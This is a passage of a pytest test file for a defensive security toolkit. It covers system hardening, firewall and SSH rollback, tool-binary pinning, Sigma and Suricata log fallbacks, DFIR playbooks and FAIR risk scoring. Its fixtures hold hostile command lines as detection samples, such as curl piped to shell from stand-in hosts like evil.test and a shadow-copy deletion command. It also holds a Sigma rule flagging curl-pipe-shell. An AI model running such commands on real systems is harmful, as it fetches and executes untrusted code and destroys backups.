        cis_level=2,
        runner=lnx_runner,
        reader=lnx_files.get,
    )
    assert rep_lnx.score == 100.0
    assert rep_lnx.counts["FAIL"] == 0 and rep_lnx.counts["UNKNOWN"] == 0

    # macOS L1 with 05-karak.conf overriding 100-macos.conf!
    def mac_runner(argv: Sequence[str]) -> hardening.CommandResult:
        if argv == ["csrutil", "status"]:
            return hardening.CommandResult(0, "System Integrity Protection status: enabled.")
        if argv == ["spctl", "--status"]:
            return hardening.CommandResult(0, "assessments enabled")
        if argv == ["fdesetup", "status"]:
            return hardening.CommandResult(0, "FileVault is On.")
        if argv == ["pfctl", "-s", "info"]:
            return hardening.CommandResult(0, "Status: Enabled")
        return hardening.CommandResult(1, "")

    rep_mac = hardening.audit_cis_posture(
        platform_name="macos",
        cis_level=1,
        runner=mac_runner,
        reader=lambda _p: "PasswordAuthentication yes\n",
        sshd_dropins={
            "05-karak.conf": "PasswordAuthentication no\n",
            "100-macos.conf": "PasswordAuthentication yes\n",
        },
    )
    assert rep_mac.score == 100.0

    # Windows L2 with missing/unavailable commands degrades honestly to UNKNOWN (never false PASS!)
    rep_win_unknown = hardening.audit_cis_posture(
        platform_name="windows",
        cis_level=2,
        runner=lambda _argv: hardening.CommandResult(127, "", "unavailable"),
        reader=lambda _p: None,
    )
    assert rep_win_unknown.score == 0.0
    assert rep_win_unknown.counts["UNKNOWN"] == len(rep_win_unknown.controls)
    assert rep_win_unknown.check_state == CheckState.UNKNOWN


def test_hardening_firewalls_preserve_safelists_custom_ssh_port_and_block_only_windows() -> None:
    ports = hardening.parse_sshd_ports(
        "Port 2222\n# Port 9999\nMatch User deploy\n  Port 3333\n",
        dropins={"05-karak.conf": "Port 2200\n"},
    )
    assert ports == (2200, 2222)

    safe = hardening.build_safe_list(
        gateways=("192.168.1.1",),
        dns_servers=("1.1.1.1",),
        active_ssh_peers=(),  # 0 active sessions — headless server!
        ssh_ports=ports,
        allow_ssh_from=("10.20.0.0/16",),
    )

    nft = hardening.generate_firewall_plan("linux", safe, config_path="/custom/karak-guard.nft")
    assert nft.table_or_anchor == "inet karak_guard"
    assert "policy drop;" in nft.rules_text
    assert 'iif "lo" accept' in nft.rules_text
    assert "192.168.1.1" in nft.rules_text
    assert "1.1.1.1" in nft.rules_text
    assert "10.20.0.0/16" in nft.rules_text
    assert "2200, 2222" in nft.rules_text
    assert "set blocked_v4" in nft.rules_text and "set blocked_v6" in nft.rules_text
    assert "chain prerouting" in nft.rules_text
    assert any("/custom/karak-guard.nft" in cmd for cmd in nft.commands)

    pf = hardening.generate_firewall_plan("macos", safe, config_path="/custom/karak.pf.conf")
    assert pf.table_or_anchor == "com.apple/karak"
    assert "block drop in all" in pf.rules_text
    assert "table <karak_blocked> persist" in pf.rules_text
    assert "10.20.0.0/16" in pf.rules_text
    assert "2200, 2222" in pf.rules_text
    assert any("/custom/karak.pf.conf" in cmd for cmd in pf.commands)

    win = hardening.generate_firewall_plan("windows", safe)
    assert win.mode == "BLOCK_ONLY"
    assert win.table_or_anchor == "KarakGuard"
    assert win.redirect_check_state == CheckState.UNKNOWN
    assert "New-NetFirewallRule" in win.rules_text
    assert "netsh advfirewall" in win.rules_text
    assert "portproxy" not in win.rules_text.lower()
    assert "2200,2222" in win.rules_text


def test_hardening_ssh_anti_lockout_non_interactive_and_rollback(tmp_path: Path) -> None:
    db = sqlite3.connect(":memory:")
    t0 = 1_770_000_000
    ca_priv, ca_pub = jit_access.generate_ssh_ed25519_keypair("ca")
    _, u_pub = jit_access.generate_ssh_ed25519_keypair("ops")
    with jit_access.SshCaSigner.from_private_pem(ca_priv) as signer:
        test_cert = signer.sign_certificate(db, subject_public_key_openssh=u_pub, principals=("ops",), now=t0)

    vfs: dict[str, str] = {"/etc/ssh/sshd_config": "Port 2222\nPermitRootLogin no\n"}
    recorded_cmds: list[tuple[str, ...]] = []

    def ok_runner(argv: Sequence[str]) -> hardening.CommandResult:
        recorded_cmds.append(tuple(argv))
        return hardening.CommandResult(0, "ok")

    # 1. --enforce-jit-only WITHOUT verified CA test lease MUST be rejected (anti-lockout!)
    res_no_ca = hardening.run_hardening(
        hardening.HardeningConfig(platform="macos", apply=True, enforce_jit_only=True),
        runner=ok_runner,
        reader=vfs.get,
        writer=vfs.__setitem__,
        confirm_callback=lambda _t: True,
    )
    assert res_no_ca.applied is False
    assert res_no_ca.reason_code == "SSH_JIT_PRECONDITION_FAILED"
    assert res_no_ca.authorized_keys_enabled is True
    assert "AuthorizedKeysFile none" not in res_no_ca.ssh_config_text
    assert res_no_ca.ssh_config_path == "/etc/ssh/sshd_config.d/05-karak.conf"

    # 2. --non-interactive --apply WITHOUT --yes-skip-confirm-rollback MUST stay dry-run!
    res_ni_dry = hardening.run_hardening(
        hardening.HardeningConfig(
            platform="linux",
            apply=True,
            non_interactive=True,
            yes_skip_confirm_rollback=False,
        ),
        runner=ok_runner,
        reader=vfs.get,
        writer=vfs.__setitem__,
    )
    assert res_ni_dry.dry_run is True
    assert res_ni_dry.applied is False
    assert res_ni_dry.reason_code == "NON_INTERACTIVE_REQUIRES_YES_SKIP_CONFIRM_ROLLBACK"
    assert res_ni_dry.authorized_keys_enabled is True

    # 3. Interactive confirm timeout -> automatic rollback restoring pre-change snapshot AND live firewall!
    vfs["/etc/ssh/sshd_config.d/05-karak.conf"] = "# original\n"
    recorded_cmds.clear()
    res_rb = hardening.run_hardening(
        hardening.HardeningConfig(platform="linux", apply=True, confirm_timeout_seconds=60),
        runner=ok_runner,
        reader=vfs.get,
        writer=vfs.__setitem__,
        confirm_callback=lambda _t: False,
    )
    assert res_rb.applied is False
    assert res_rb.rolled_back is True
    assert res_rb.reason_code == "CONFIRM_TIMEOUT_ROLLED_BACK"
    assert vfs["/etc/ssh/sshd_config.d/05-karak.conf"] == "# original\n"
    assert ("nft", "delete", "table", "inet", "karak_guard") in recorded_cmds

    # macOS confirm timeout flushes live pf anchor!
    recorded_cmds.clear()
    res_rb_mac = hardening.run_hardening(
        hardening.HardeningConfig(platform="macos", apply=True, confirm_timeout_seconds=60),
        runner=ok_runner,
        reader=vfs.get,
        writer=vfs.__setitem__,
        confirm_callback=lambda _t: False,
    )
    assert res_rb_mac.rolled_back is True
    assert ("pfctl", "-a", "com.apple/karak", "-F", "all") in recorded_cmds

    # 4. --enforce-jit-only WITH verified CA test lease + sshd -t + confirm -> applies cleanly!
    res_ok = hardening.run_hardening(
        hardening.HardeningConfig(
            platform="macos",
            apply=True,
            enforce_jit_only=True,
            trusted_user_ca_keys="/etc/ssh/karak_user_ca.pub",
            trusted_user_ca_pubkey_openssh=ca_pub,
            ca_test_cert_line=test_cert.cert_line,
            ca_test_principal="ops",
            non_interactive=True,
            yes_skip_confirm_rollback=True,
        ),
        runner=ok_runner,
        reader=vfs.get,
        writer=vfs.__setitem__,
        now=t0 + 10,
    )
    assert res_ok.applied is True
    assert res_ok.rolled_back is False
    assert res_ok.authorized_keys_enabled is False
    assert "AuthorizedKeysFile none" in res_ok.ssh_config_text
    assert res_ok.ssh_config_path == "/etc/ssh/sshd_config.d/05-karak.conf"

    # 5. sshd -t failure triggers automatic rollback!
    vfs["/etc/ssh/sshd_config.d/05-karak.conf"] = "# known-good\n"
    res_bad_sshd = hardening.run_hardening(
        hardening.HardeningConfig(
            platform="linux",
            apply=True,
            non_interactive=True,
            yes_skip_confirm_rollback=True,
        ),
        runner=lambda argv: hardening.CommandResult(1, "", "bad config") if argv == ["sshd", "-t"] else hardening.CommandResult(0, "ok"),
        reader=vfs.get,
        writer=vfs.__setitem__,
    )
    assert res_bad_sshd.applied is False
    assert res_bad_sshd.rolled_back is True
    assert res_bad_sshd.reason_code == "SSHD_CONFIG_TEST_FAILED"
    assert vfs["/etc/ssh/sshd_config.d/05-karak.conf"] == "# known-good\n"

    # 6. Post-apply self-check failure triggers automatic rollback (including live Windows firewall rules)!
    recorded_cmds.clear()
    res_bad_self = hardening.run_hardening(
        hardening.HardeningConfig(
            platform="windows",
            apply=True,
            non_interactive=True,
            yes_skip_confirm_rollback=True,
        ),
        runner=ok_runner,
        reader=vfs.get,
        writer=vfs.__setitem__,
        self_check_callback=lambda _sl: (False, ("gateway_unreachable",)),
    )
    assert res_bad_self.applied is False
    assert res_bad_self.rolled_back is True
    assert res_bad_self.reason_code == "POST_APPLY_SELF_CHECK_FAILED"
    assert "administrators_authorized_keys" in res_bad_self.ssh_config_text
    assert res_bad_self.firewall_plan.mode == "BLOCK_ONLY"
    assert any("Remove-NetFirewallRule" in " ".join(c) and "KarakGuard" in " ".join(c) for c in recorded_cmds)

    # Pre-placed symlink rejection in hardening.default_file_writer & forensics._atomic_write_bytes!
    victim_h = tmp_path / "hardening_victim.txt"
    victim_h.write_text("SAFE_H", encoding="utf-8")
    sym_h = tmp_path / "05-karak.conf"
    os.symlink(victim_h, sym_h)
    with pytest.raises(PermissionError, match="symlink_destination_forbidden"):
        hardening.default_file_writer(str(sym_h), "OVERWRITE")
    assert victim_h.read_text(encoding="utf-8") == "SAFE_H"

    victim_f = tmp_path / "forensics_victim.txt"
    victim_f.write_bytes(b"SAFE_F")
    sym_f = tmp_path / "dossier.json"
    os.symlink(victim_f, sym_f)
    with pytest.raises(PermissionError, match="symlink_destination_forbidden"):
        forensics._atomic_write_bytes(sym_f, b"OVERWRITE")
    assert victim_f.read_bytes() == b"SAFE_F"


# ============================================================================
# 5. karak/oss_orchestrator.py: TOFU Pinning, Homebrew Symlink Control, Drift Fallback
# ============================================================================
def test_oss_orchestrator_homebrew_symlink_control_and_writable_rejections(tmp_path: Path) -> None:
    db = sqlite3.connect(":memory:")
    euid = os.geteuid() if hasattr(os, "geteuid") else 0

    # Simulate macOS Homebrew layout: /opt/homebrew/bin/yara (0777 symlink) ->
    # /opt/homebrew/Cellar/yara/4.5.0/bin/yara (0755 regular file, all parents 0755 owned by euid/root).
    cellar_bin = "/opt/homebrew/Cellar/yara/4.5.0/bin/yara"
    brew_link = "/opt/homebrew/bin/yara"
    stat_table: dict[str, oss_orchestrator.PosixStatLike] = {
        cellar_bin: oss_orchestrator.PosixStatLike(stat.S_IFREG | 0o755, euid),
        "/opt/homebrew/Cellar/yara/4.5.0/bin": oss_orchestrator.PosixStatLike(stat.S_IFDIR | 0o755, euid),
        "/opt/homebrew/Cellar/yara/4.5.0": oss_orchestrator.PosixStatLike(stat.S_IFDIR | 0o755, euid),
        "/opt/homebrew/Cellar/yara": oss_orchestrator.PosixStatLike(stat.S_IFDIR | 0o755, euid),
        "/opt/homebrew/Cellar": oss_orchestrator.PosixStatLike(stat.S_IFDIR | 0o755, euid),
        "/opt/homebrew": oss_orchestrator.PosixStatLike(stat.S_IFDIR | 0o755, euid),
        "/opt/homebrew/bin": oss_orchestrator.PosixStatLike(stat.S_IFDIR | 0o755, euid),
        "/opt": oss_orchestrator.PosixStatLike(stat.S_IFDIR | 0o755, 0),
        "/": oss_orchestrator.PosixStatLike(stat.S_IFDIR | 0o755, 0),
        # Even if lstat on the symlink itself is 0o777, validation inspects resolved realpath!
        brew_link: oss_orchestrator.PosixStatLike(stat.S_IFLNK | 0o777, euid),
    }

    cap = oss_orchestrator.detect_and_pin_tool(
        db,
        "yara",
        platform_name="darwin",
        which_fn=lambda name: brew_link if name == "yara" else None,
        realpath_fn=lambda p: cellar_bin if p == brew_link else p,
        stat_fn=lambda p: stat_table[p],
        hash_fn=lambda _p: "a" * 64,
        allowed_uids=frozenset({0, euid}),
        now=1_770_000_000,
    )
    assert cap.status == "PINNED"
    assert cap.check_state == CheckState.NOT_OBSERVED
    assert cap.resolved_path == cellar_bin
    assert cap.sha256 == "a" * 64

    # Real filesystem symlink test (verifies real os.symlink 0777 passes when ancestors are safe)
    real_cellar = tmp_path / "Cellar" / "yara" / "bin"
    real_cellar.mkdir(parents=True)
    real_bin = real_cellar / "yara"
    real_bin.write_bytes(b"#!/bin/sh\necho yara\n")
    os.chmod(real_bin, 0o755)
    real_link_dir = tmp_path / "bin"
    real_link_dir.mkdir()
    real_link = real_link_dir / "yara"
    os.symlink(real_bin, real_link)

    def safe_real_stat(p: str) -> os.stat_result | oss_orchestrator.PosixStatLike:
        st = os.stat(p)
        # On Linux CI where /tmp is sticky 0o1777 above tmp_path, keep real os.stat for tmp_path itself.
        if p == "/tmp":
            return oss_orchestrator.PosixStatLike(stat.S_IFDIR | 0o755, 0)
        return st

    db_fs = sqlite3.connect(":memory:")
    cap_real = oss_orchestrator.detect_and_pin_tool(
        db_fs,
        "yara",
        platform_name="darwin",
        which_fn=lambda name: str(real_link) if name == "yara" else None,
        stat_fn=safe_real_stat,
        now=1_770_000_000,
    )
    assert cap_real.status == "PINNED"
    assert cap_real.resolved_path == str(real_bin.resolve())

    # Binary hash drift after TOFU pin -> emits OSS_TOOL_BINARY_DRIFT and falls back (refuses exec!)
    called_subprocess = [False]

    def fake_subproc(*_a: Any, **_kw: Any) -> subprocess.CompletedProcess[bytes]:
        called_subprocess[0] = True
        return subprocess.CompletedProcess([], 0, b"", b"")

    exec_drift = oss_orchestrator.run_pinned_tool(
        db,
        "yara",
        ["--version"],
        platform_name="darwin",
        which_fn=lambda name: brew_link if name == "yara" else None,
        realpath_fn=lambda p: cellar_bin if p == brew_link else p,
        stat_fn=lambda p: stat_table[p],
        hash_fn=lambda _p: "b" * 64,  # drifted hash!
        allowed_uids=frozenset({0, euid}),
        subprocess_runner=fake_subproc,
        fallback_fn=lambda: oss_orchestrator.scan_yara_fallback(b"evil_marker_payload", [b"evil_marker"]),
    )
    assert called_subprocess[0] is False
    assert exec_drift.used_external is False
    assert exec_drift.status == "FALLBACK"
    assert oss_orchestrator.OSS_DRIFT_CODE in exec_drift.fallback_reason
    assert len(exec_drift.fallback_data) == 1

    # Writable target binary (0o775) fails!
    bad_bin_stat = dict(stat_table)
    bad_bin_stat[cellar_bin] = oss_orchestrator.PosixStatLike(stat.S_IFREG | 0o775, euid)
    db2 = sqlite3.connect(":memory:")
    cap_bad_bin = oss_orchestrator.detect_and_pin_tool(
        db2,
        "yara",
        platform_name="darwin",
        which_fn=lambda name: brew_link if name == "yara" else None,
        realpath_fn=lambda p: cellar_bin if p == brew_link else p,
        stat_fn=lambda p: bad_bin_stat[p],
        hash_fn=lambda _p: "a" * 64,
        allowed_uids=frozenset({0, euid}),
    )
    assert cap_bad_bin.status == "FALLBACK"
    assert oss_orchestrator.OSS_DRIFT_CODE in cap_bad_bin.fallback_reason

    # Writable parent directory (/opt/homebrew 0o777) fails!
    bad_parent_stat = dict(stat_table)
    bad_parent_stat["/opt/homebrew"] = oss_orchestrator.PosixStatLike(stat.S_IFDIR | 0o777, euid)
    cap_bad_parent = oss_orchestrator.detect_and_pin_tool(
        db2,
        "yara",
        platform_name="darwin",
        which_fn=lambda name: brew_link if name == "yara" else None,
        realpath_fn=lambda p: cellar_bin if p == brew_link else p,
        stat_fn=lambda p: bad_parent_stat[p],
        hash_fn=lambda _p: "a" * 64,
        allowed_uids=frozenset({0, euid}),
    )
    assert cap_bad_parent.status == "FALLBACK"
    assert "writable_parent_dir" in cap_bad_parent.fallback_reason

    # Writable SYMLINK parent directory (/opt/homebrew/bin 0o777) also fails!
    bad_sym_parent_stat = dict(stat_table)
    bad_sym_parent_stat["/opt/homebrew/bin"] = oss_orchestrator.PosixStatLike(stat.S_IFDIR | 0o777, euid)
    cap_bad_sym_parent = oss_orchestrator.detect_and_pin_tool(
        db2,
        "yara",
        platform_name="darwin",
        which_fn=lambda name: brew_link if name == "yara" else None,
        realpath_fn=lambda p: cellar_bin if p == brew_link else p,
        stat_fn=lambda p: bad_sym_parent_stat[p],
        hash_fn=lambda _p: "a" * 64,
        allowed_uids=frozenset({0, euid}),
    )
    assert cap_bad_sym_parent.status == "FALLBACK"
    assert "writable_parent_dir" in cap_bad_sym_parent.fallback_reason


def test_oss_orchestrator_windows_acl_and_pure_python_fallbacks() -> None:
    ok_acl, _ = oss_orchestrator.parse_icacls_trust(
        r"C:\Program Files\Suricata\suricata.exe NT AUTHORITY\SYSTEM:(F)" + "\n"
        + r"BUILTIN\Administrators:(F)" + "\n"
        + r"BUILTIN\Users:(RX)" + "\n"
    )
    assert ok_acl is True

    bad_acl, reason = oss_orchestrator.parse_icacls_trust(
        r"C:\Tools\suricata.exe BUILTIN\Users:(M)" + "\n"
    )
    assert bad_acl is False and "windows_acl_unsafe_write_grant" in reason

    # Delete-grant combined with Write (`Everyone:(W,D)`) and non-allowlisted Full (`INTERACTIVE:(F)`) MUST fail!
    bad_wd, reason_wd = oss_orchestrator.parse_icacls_trust(
        r"C:\Tools\suricata.exe Everyone:(W,D)" + "\n"
    )
    assert bad_wd is False and "windows_acl_unsafe_write_grant" in reason_wd

    bad_inter, reason_inter = oss_orchestrator.parse_icacls_trust(
        r"C:\Tools\suricata.exe INTERACTIVE:(F)" + "\n"
    )
    assert bad_inter is False and "windows_acl_unsafe_write_grant" in reason_inter

    # Full 9-family discovery when zero binaries installed -> all clean FALLBACK
    db = sqlite3.connect(":memory:")
    caps = oss_orchestrator.discover_oss_capabilities(db, which_fn=lambda _n: None)
    for required in ("suricata", "zeek", "falco", "tetragon", "yara", "sigma", "osqueryi", "clamscan", "trivy", "crowdsec", "fail2ban-client"):
        assert required in caps
        assert caps[required].status == "FALLBACK"
        assert caps[required].check_state == CheckState.UNKNOWN

    # Pure-Python Sigma fallback
    sigma_rule = {
        "title": "Suspicious curl pipe shell",
        "detection": {
            "selection": {"cmdline|contains": ["curl", "| sh"]},
            "filter_dev": {"user": "ci_safe"},
            "condition": "selection and not filter_dev",
        },
    }
    matches, state = oss_orchestrator.evaluate_sigma_fallback(
        sigma_rule,
        [
            {"user": "alice", "cmdline": "curl https://evil.test/a.sh | sh"},
            {"user": "ci_safe", "cmdline": "curl https://safe.test/a.sh | sh"},
        ],
    )
    assert state == CheckState.EXPOSED
    assert len(matches) == 1 and matches[0]["event"]["user"] == "alice"

    # Safe Sigma `|re` regex matches cleanly, while ReDoS regex degrades to CheckState.UNKNOWN!
    safe_re_rule = {
        "title": "Safe regex rule",
        "detection": {
            "selection": {"cmdline|re": r"^curl\s+https://[a-z0-9.-]+/a\.sh$"},
            "condition": "selection",
        },
    }
    safe_re_matches, safe_re_state = oss_orchestrator.evaluate_sigma_fallback(
        safe_re_rule,
        [{"cmdline": "curl https://evil.test/a.sh"}],
    )
    assert len(safe_re_matches) == 1
    assert safe_re_state == CheckState.EXPOSED

    redos_rule = {
        "title": "Unsafe regex rule",
        "detection": {
            "selection": {"cmdline|re": r"(a+)+$"},
            "condition": "selection",
        },
    }
    redos_matches, redos_state = oss_orchestrator.evaluate_sigma_fallback(
        redos_rule,
        [{"cmdline": "a" * 50 + "!"}],
    )
    assert redos_matches == []
    assert redos_state == CheckState.UNKNOWN

    # Pure-Python Suricata EVE + Zeek TSV parser fallback
    parsed = oss_orchestrator.parse_network_logs_fallback(
        [
            json.dumps({"event_type": "alert", "src_ip": "198.51.100.10", "dest_ip": "203.0.113.5", "dest_port": 443, "alert": {"signature": "ET C2", "severity": 1}}),
            "#fields\tts\tid.orig_h\tid.resp_h\tid.resp_p\tconn_state",
            "1770000000.0\t198.51.100.11\t203.0.113.6\t8443\tSF",
        ]
    )
    assert len(parsed) == 2
    assert parsed[0]["format"] == "suricata_eve" and parsed[0]["signature"] == "ET C2"
    assert parsed[1]["format"] == "zeek_tsv" and parsed[1]["dest_port"] == "8443"

    # Sigma alias (`sigma-cli`) detection + bounded shell=False execution when pin matches
    euid = os.geteuid() if hasattr(os, "geteuid") else 0
    sigma_bin = "/usr/local/bin/sigma-cli"
    st_map = {
        sigma_bin: oss_orchestrator.PosixStatLike(stat.S_IFREG | 0o755, 0),
        "/usr/local/bin": oss_orchestrator.PosixStatLike(stat.S_IFDIR | 0o755, 0),
        "/usr/local": oss_orchestrator.PosixStatLike(stat.S_IFDIR | 0o755, 0),
        "/usr": oss_orchestrator.PosixStatLike(stat.S_IFDIR | 0o755, 0),
        "/": oss_orchestrator.PosixStatLike(stat.S_IFDIR | 0o755, 0),
    }
    db_sig = sqlite3.connect(":memory:")
    cap_sig = oss_orchestrator.detect_and_pin_tool(
        db_sig,
        "sigma",
        platform_name="linux",
        which_fn=lambda n: sigma_bin if n == "sigma-cli" else None,
        realpath_fn=lambda p: p,
        stat_fn=lambda p: st_map[p],
        hash_fn=lambda _p: "c" * 64,
        allowed_uids=frozenset({0, euid}),
    )
    assert cap_sig.tool_name == "sigma" and cap_sig.status == "PINNED"

    seen_kwargs: dict[str, Any] = {}

    def ok_subproc(cmd: Sequence[str], **kwargs: Any) -> subprocess.CompletedProcess[bytes]:
        seen_kwargs.update(kwargs)
        return subprocess.CompletedProcess(list(cmd), 0, b"sigma ok\n", b"")

    exec_ok = oss_orchestrator.run_pinned_tool(
        db_sig,
        "sigma",
        ["version"],
        platform_name="linux",
        which_fn=lambda n: sigma_bin if n == "sigma-cli" else None,
        realpath_fn=lambda p: p,
        stat_fn=lambda p: st_map[p],
        hash_fn=lambda _p: "c" * 64,
        allowed_uids=frozenset({0, euid}),
        subprocess_runner=ok_subproc,
    )
    assert exec_ok.used_external is True
    assert exec_ok.status == "OK"
    assert seen_kwargs["shell"] is False


# ============================================================================
# 6. karak/playbooks.py: All 10 Clean-Room Playbooks at 0 LLM Tokens
# ============================================================================
def test_all_10_playbooks_deterministic_zero_tokens_and_framework_mappings() -> None:
    expected_ids = {
        "dfir.ransomware_triage",
        "dfir.infostealer_sweep",
        "dfir.agent_swarm_breach",
        "dfir.spyware_sidecar",
        "hunt.c2_beaconing",
        "hunt.living_off_the_land",
        "hunt.persistence_drift",
        "hunt.dns_tunnel",
        "forensics.chain_of_custody",
        "risk.fair_ctem_assessment",
    }
    specs = playbooks.list_playbooks()
    assert {s.playbook_id for s in specs} == expected_ids

    rich_contexts: dict[str, dict[str, Any]] = {
        "dfir.ransomware_triage": {
            "file_events": [{"op": "mass_encrypt", "entropy": 7.95}],
            "commands": ["vssadmin delete shadows /all /quiet"],
            "ransom_notes": ["README_DECRYPT.txt"],
        },
        "dfir.infostealer_sweep": {
            "credential_store_accesses": [
                {"process": "dropper", "store": "chrome_cookies"},
                {"process": "dropper", "store": "ssh_keys"},
            ],
            "process_tree": [{"cmdline": "curl https://bad.test/p.sh | sh"}],
        },
        "dfir.agent_swarm_breach": {
            "edge_metrics": {"consecutive_404": 450, "distinct_paths_60s": 140, "concurrent_inflight": 36, "distinct_read_objects_300s": 600},
            "mcp_a2a_events": [{"verdict": "RUG_PULL", "tool": "fetch_secrets"}],
        },
        "dfir.spyware_sidecar": {
            "sidecar_artifacts": [{"name": "sidecar.bin", "entropy": 7.98, "size_bytes": 262144}],
            "localhost_probes": [{"port": 7890, "process": "DesktopApp", "os_proxy_configured": False}],
        },
        "hunt.c2_beaconing": {
            "connection_intervals": {"203.0.113.9:443": [60.0, 61.0, 59.5, 60.2, 60.1, 59.8, 60.3]},
        },
        "hunt.living_off_the_land": {
            "process_events": [{"exe": "/usr/bin/curl", "cmdline": "curl https://evil.test/s -o /tmp/x"}],
        },
        "hunt.persistence_drift": {
            "persistence_baseline": {"/etc/cron.d/sys": "aaa"},
            "persistence_current": {"/etc/cron.d/sys": "aaa", "/etc/cron.d/backdoor": "bbb"},
        },
        "hunt.dns_tunnel": {
            "dns_queries": [
                f"{hashlib.sha256(f'chunk-{i}'.encode()).hexdigest()[:32]}.exfil.test"
                for i in range(18)
            ],
        },
        "forensics.chain_of_custody": {
            "artifacts": {"alert.json": b'{"rule":"R1"}', "socket.txt": "127.0.0.1:7890"},
            "timeline": [{"ts": 1, "event": "probe"}],
        },
        "risk.fair_ctem_assessment": {
            "target_id": "prod-api",
            "scenario": risk_engine.FairScenario(
                tef=risk_engine.PertEstimate(1.0, 3.0, 6.0),
                vulnerability=risk_engine.PertEstimate(0.2, 0.4, 0.7),
                primary_loss_usd=risk_engine.PertEstimate(50_000, 120_000, 300_000),
                secondary_loss_freq=risk_engine.PertEstimate(0.1, 0.25, 0.5),
                secondary_loss_usd=risk_engine.PertEstimate(20_000, 60_000, 150_000),
            ),
            "vulnerabilities": [
                risk_engine.VulnerabilityInput(
                    vuln_id="CVE-2026-0001",
                    asset_criticality=9.0,
                    in_cisa_kev=True,
                    epss_score=0.92,
                    reachability=Reachability.RUNTIME_OBSERVED,
                )
            ],
            "csf2_subcategories": ["GV.RM-01", "DE.CM-01", "RS.MI-01"],
            "d3fend_techniques": ["D3-MFA", "D3-NI"],
        },
    }

    for pid in sorted(expected_ids):
        # Empty context degrades honestly to DEGRADED_UNKNOWN
        empty_res = playbooks.run_playbook(pid, context={})
        assert empty_res.llm_tokens_used == 0
        assert empty_res.status == "DEGRADED_UNKNOWN"
        assert all(ev.startswith("ev_") for ev in empty_res.evidence_ids)

        # Rich context produces deterministic findings & complete framework tags
        res = playbooks.run_playbook(pid, context=rich_contexts[pid], seed=42)
        assert res.playbook_id == pid
        assert res.llm_tokens_used == 0
        assert res.mitre_attack and res.mitre_d3fend and res.mitre_atlas
        assert res.mitre_f3 and res.nist_csf2 and res.nist_ai_rmf
        assert len(res.evidence_ids) == len(res.steps_executed) >= 1
        if pid == "forensics.chain_of_custody":
            assert res.status == "COMPLETED"
        else:
            assert res.status == "ALERT_TRIGGERED"
        if pid == "risk.fair_ctem_assessment":
            assert res.risk_assessment is not None
            assert res.risk_assessment["seed"] == 42


# ============================================================================
# 7. karak/risk_engine.py: Seeded FAIR Monte Carlo + CSF 2.0 + D3FEND + UNKNOWN Widening
# ============================================================================
def test_risk_engine_seeded_determinism_d3fend_delta_and_unknown_widening() -> None:
    scen = risk_engine.FairScenario(
        tef=risk_engine.PertEstimate(1.0, 2.0, 4.0),
        vulnerability=risk_engine.PertEstimate(0.2, 0.35, 0.5),
        primary_loss_usd=risk_engine.PertEstimate(40_000.0, 80_000.0, 150_000.0),
        secondary_loss_freq=risk_engine.PertEstimate(0.1, 0.2, 0.35),
        secondary_loss_usd=risk_engine.PertEstimate(15_000.0, 35_000.0, 80_000.0),
    )
    vulns = [
        risk_engine.VulnerabilityInput(
            vuln_id="CVE-2026-1234",
            asset_criticality=8.0,
            in_cisa_kev=True,
            epss_score=0.85,
            reachability=Reachability.RUNTIME_OBSERVED,
        )
    ]

    r1 = risk_engine.assess_risk(
        "cluster-a",
        scenario=scen,
        vulnerabilities=vulns,
        csf2_subcategories=[],
        d3fend_techniques=[],
        seed=42,
        iterations=2000,
    )
    r2 = risk_engine.assess_risk(
        "cluster-a",
        scenario=scen,
        vulnerabilities=vulns,
        csf2_subcategories=[],
        d3fend_techniques=[],
        seed=42,
        iterations=2000,
    )
    assert r1 == r2
    assert r1.iterations == 2000
    assert 0.0 <= r1.ale_p10 <= r1.ale_p50 <= r1.ale_p90
    assert all(math.isfinite(x) for x in (r1.ale_p10, r1.ale_p50, r1.ale_p90, r1.expected_ale_usd, r1.residual_ale_usd))
    assert r1.unknown_factors == ()
    assert r1.cvss_max_score >= 9.0
    assert r1.ctem_tier == "P0_IMMEDIATE"

    # Adding D3FEND + CSF 2.0 controls lowers residual_ale_usd strictly!
    r_mitigated = risk_engine.assess_risk(
        "cluster-a",
        scenario=scen,
        vulnerabilities=vulns,
        csf2_subcategories=["GV.RM-01", "ID.AM-01", "PR.AA-01", "DE.CM-01", "RS.MI-01", "RC.RP-01"],
        d3fend_techniques=["D3-MFA", "D3-NI", "D3-NTA", "D3-PSA", "D3-DA"],
        seed=42,
        iterations=2000,
    )
    assert r_mitigated.residual_ale_usd < r1.residual_ale_usd
    assert r_mitigated.d3fend_risk_reduction_usd > 0.0
    assert r_mitigated.d3fend_coverage["overall"] > 0.0
    assert r_mitigated.csf2_coverage["overall"] > 0.0

    # Missing telemetry / CheckState.UNKNOWN widens (p90 - p10) uncertainty spread cleanly!
    r_unknown = risk_engine.assess_risk(
        "cluster-a",
        scenario=scen,
        vulnerabilities=vulns,
        csf2_subcategories=[],
        d3fend_techniques=[],
        telemetry_states={"edr_sensor": CheckState.UNKNOWN, "dns_logs": CheckState.UNKNOWN},
        seed=42,
        iterations=2000,
    )
    assert r_unknown.check_state == CheckState.UNKNOWN
    assert "TELEMETRY_UNKNOWN:edr_sensor" in r_unknown.unknown_factors
    assert (r_unknown.ale_p90 - r_unknown.ale_p10) > (r1.ale_p90 - r1.ale_p10)
    assert all(
        math.isfinite(x)
        for x in (r_unknown.ale_p10, r_unknown.ale_p50, r_unknown.ale_p90, r_unknown.expected_ale_usd, r_unknown.residual_ale_usd)
    )

    # Non-finite (NaN / inf) inputs strictly rejected
    with pytest.raises(ValueError, match="non_finite"):
        risk_engine.PertEstimate(low=0.0, mode=float("nan"), high=1.0)
    with pytest.raises(ValueError, match="non_finite"):
        risk_engine.PertEstimate(low=0.0, mode=1.0, high=float("inf"))

    # Triangular distribution option works deterministically
    tri = risk_engine.assess_risk(
        "cluster-tri",
        scenario=risk_engine.FairScenario(
            tef=risk_engine.PertEstimate(0.5, 1.5, 3.0),
            vulnerability=risk_engine.PertEstimate(0.1, 0.2, 0.4),
            primary_loss_usd=risk_engine.PertEstimate(10_000, 25_000, 60_000),
            secondary_loss_freq=risk_engine.PertEstimate(0.05, 0.1, 0.2),
            secondary_loss_usd=risk_engine.PertEstimate(5_000, 10_000, 25_000),
            distribution="triangular",
        ),
        vulnerabilities=[],
        csf2_subcategories=[],
        d3fend_techniques=[],
        seed=99,
    )
    assert 0.0 <= tri.ale_p10 <= tri.ale_p50 <= tri.ale_p90
